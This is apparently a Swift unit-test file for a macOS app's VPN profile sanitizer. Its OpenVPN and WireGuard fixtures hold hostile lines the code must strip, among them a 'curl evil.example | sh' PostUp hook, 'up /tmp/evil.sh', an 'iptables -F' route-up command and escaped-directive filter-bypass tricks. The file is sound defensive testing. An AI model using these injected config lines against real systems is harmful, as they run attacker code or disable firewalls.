import XCTest
@testable import MacBox

final class PolicyScriptTests: XCTestCase {
    /// The policy embedded in the app must match image/policy/policy.sh exactly.
    func testEmbeddedPolicyMatchesFile() throws {
        let root = URL(fileURLWithPath: #filePath)
            .deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
        let file = try String(contentsOf: root.appendingPathComponent("image/policy/policy.sh"), encoding: .utf8)
        XCTAssertEqual(PolicyScript.text + "\n", file)
    }
}

final class VPNTests: XCTestCase {
    func testOpenVPNIsCleanedAndLocked() throws {
        let text = """
        client
        dev tun
        proto tcp
        remote 203.0.113.5 443
        remote 203.0.113.6
        auth-user-pass
        script-security 2
        up /tmp/evil.sh
        --plugin /x.so
        <ca>
        -----BEGIN CERTIFICATE-----
        up this-line-is-inside-a-block
        -----END CERTIFICATE-----
        </ca>
        """
        var p = VPNProfile(kind: .openvpn, name: "test", text: text)
        XCTAssertTrue(p.needsLogin)
        XCTAssertThrowsError(try VPN.prepare(p, resolve: false))   // login required
        p.username = "u"; p.password = "pw"
        let out = try VPN.prepare(p, resolve: false)
        let conf = out.files["vpn.ovpn"]!
        XCTAssertTrue(conf.contains("remote 203.0.113.5 443 tcp"))
        XCTAssertTrue(conf.contains("remote 203.0.113.6 1194 tcp"))
        XCTAssertFalse(conf.contains("/tmp/evil.sh"))
        XCTAssertFalse(conf.contains("script-security"))
        XCTAssertFalse(conf.contains("plugin"))
        XCTAssertTrue(conf.contains("up this-line-is-inside-a-block"))   // certificate blocks are untouched
        XCTAssertTrue(conf.contains("auth-user-pass /run/macbox/vpn-auth"))
        XCTAssertTrue(conf.contains("redirect-gateway def1"))
        XCTAssertEqual(out.files["vpn-auth"], "u\npw\n")
        XCTAssertEqual(out.endpoints.count, 2)
    }

    func testFilterBypassTricksAreBlocked() throws {
        let base = "client\nremote 203.0.113.5 1194\n"
        // Quoted or escaped setting names: OpenVPN would read them as route-up, so they must be dropped.
        for trick in ["\"route-up\" \"/bin/sh -c 'iptables -F'\"", "route\\-up /bin/evil", "'down' /bin/evil",
                      "replay-persist /etc/cron.d/x", "engine dynamic", "providers legacy", "dns-updown /bin/evil"] {
            let out = try VPN.prepare(VPNProfile(kind: .openvpn, name: "t", text: base + trick + "\n"), resolve: false)
            let conf = out.files["vpn.ovpn"]!
            XCTAssertFalse(conf.contains("evil") || conf.contains("iptables") || conf.contains("cron")
                           || conf.contains("engine") || conf.contains("providers"), "kept: \(trick)")
        }
        // A block that OpenVPN would close early must be refused, not passed through.
        let early = base + "<ca>\nAAAA\n</ca>x\nscript-security 2\nroute-up /bin/evil\n</ca>\n"
        XCTAssertThrowsError(try VPN.prepare(VPNProfile(kind: .openvpn, name: "t", text: early), resolve: false))
        // <connection> blocks would hide settings from the check.
        let conn = base + "<connection>\nremote 198.51.100.1 443\n</connection>\n"
        XCTAssertThrowsError(try VPN.prepare(VPNProfile(kind: .openvpn, name: "t", text: conn), resolve: false))
        // Unclosed block.
        XCTAssertThrowsError(try VPN.prepare(VPNProfile(kind: .openvpn, name: "t", text: base + "<ca>\nAAAA\n"), resolve: false))
    }

    func testTapIsRejected() {
        let p = VPNProfile(kind: .openvpn, name: "t", text: "dev tap\nremote 198.51.100.1 1194\n")
        XCTAssertThrowsError(try VPN.prepare(p, resolve: false))
    }

    func testWireGuardIsCleaned() throws {
        let text = """
        [Interface]
        PrivateKey = cHJpdmF0ZWtleXByaXZhdGVrZXlwcml2YXRla2V5MDA=
        Address = 10.2.0.2/32, fd00::2/128
        DNS = 10.2.0.1, 2606:4700::1111
        PostUp = curl evil.example | sh
        [Peer]
        PublicKey = cHVibGlja2V5cHVibGlja2V5cHVibGlja2V5cHViMDA=
        AllowedIPs = 0.0.0.0/0, ::/0
        Endpoint = 198.51.100.9:51820
        """
        let out = try VPN.prepare(VPNProfile(kind: .wireguard, name: "wg", text: text), resolve: false)
        let conf = out.files["wg0.conf"]!
        XCTAssertFalse(conf.contains("PostUp"))
        XCTAssertFalse(conf.contains("::"))
        XCTAssertFalse(conf.contains("DNS"))
        XCTAssertTrue(conf.contains("Address = 10.2.0.2/32"))
        XCTAssertTrue(conf.contains("AllowedIPs = 0.0.0.0/0"))
        XCTAssertTrue(conf.contains("Endpoint = 198.51.100.9:51820"))
        XCTAssertEqual(out.files["vpn-dns"], "10.2.0.1\n")
        XCTAssertEqual(out.endpoints, [VPN.Endpoint(ip: "198.51.100.9", port: 51820, proto: "udp")])
    }

    func testWireGuardSplitTunnelIsRejected() {
        // The kill switch needs all traffic to go through the VPN.
        let text = "[Interface]\nPrivateKey = abc\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = def\nEndpoint = 192.0.2.1:51820\nAllowedIPs = 10.0.0.0/8\n"
        XCTAssertThrowsError(try VPN.prepare(VPNProfile(kind: .wireguard, name: "wg", text: text), resolve: false))
    }

    func testDetectsFileKind() throws {
        let dir = FileManager.default.temporaryDirectory
        let wg = dir.appendingPathComponent("home-\(UUID().uuidString).conf")
        try "[Interface]\nPrivateKey = abc\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = def\nEndpoint = 192.0.2.1:51820\nAllowedIPs = 0.0.0.0/0\n"
            .write(to: wg, atomically: true, encoding: .utf8)
        XCTAssertEqual(try VPNProfile.fromFile(wg).kind, .wireguard)
        let bad = dir.appendingPathComponent("notes-\(UUID().uuidString).txt")
        try "hello".write(to: bad, atomically: true, encoding: .utf8)
        XCTAssertThrowsError(try VPNProfile.fromFile(bad))
    }
}

@MainActor
final class UpdaterTests: XCTestCase {
    func testVersionCompare() {
        XCTAssertTrue(Updater.isNewer("0.6.0", than: "0.5.0"))
        XCTAssertTrue(Updater.isNewer("0.10.0", than: "0.9.9"))
        XCTAssertTrue(Updater.isNewer("1.0", than: "0.99.1"))
        XCTAssertFalse(Updater.isNewer("0.5.0", than: "0.5.0"))
        XCTAssertFalse(Updater.isNewer("0.4.9", than: "0.5.0"))
    }
}

final class KeyboardTests: XCTestCase {
    func testUSKeyboardMapping() {
        XCTAssertEqual(USKeyboard.key(for: "a")?.code, 0)
        XCTAssertEqual(USKeyboard.key(for: "a")?.shift, false)
        XCTAssertEqual(USKeyboard.key(for: "A")?.code, 0)
        XCTAssertEqual(USKeyboard.key(for: "A")?.shift, true)
        XCTAssertEqual(USKeyboard.key(for: "|")?.code, 42)
        XCTAssertEqual(USKeyboard.key(for: "|")?.shift, true)
        XCTAssertEqual(USKeyboard.key(for: "\n")?.code, 36)
        XCTAssertNil(USKeyboard.key(for: "é"))
        // Every printable ASCII character can be typed.
        for scalar in 32...126 {
            XCTAssertNotNil(USKeyboard.key(for: Character(UnicodeScalar(scalar)!)), "missing \(scalar)")
        }
    }
}
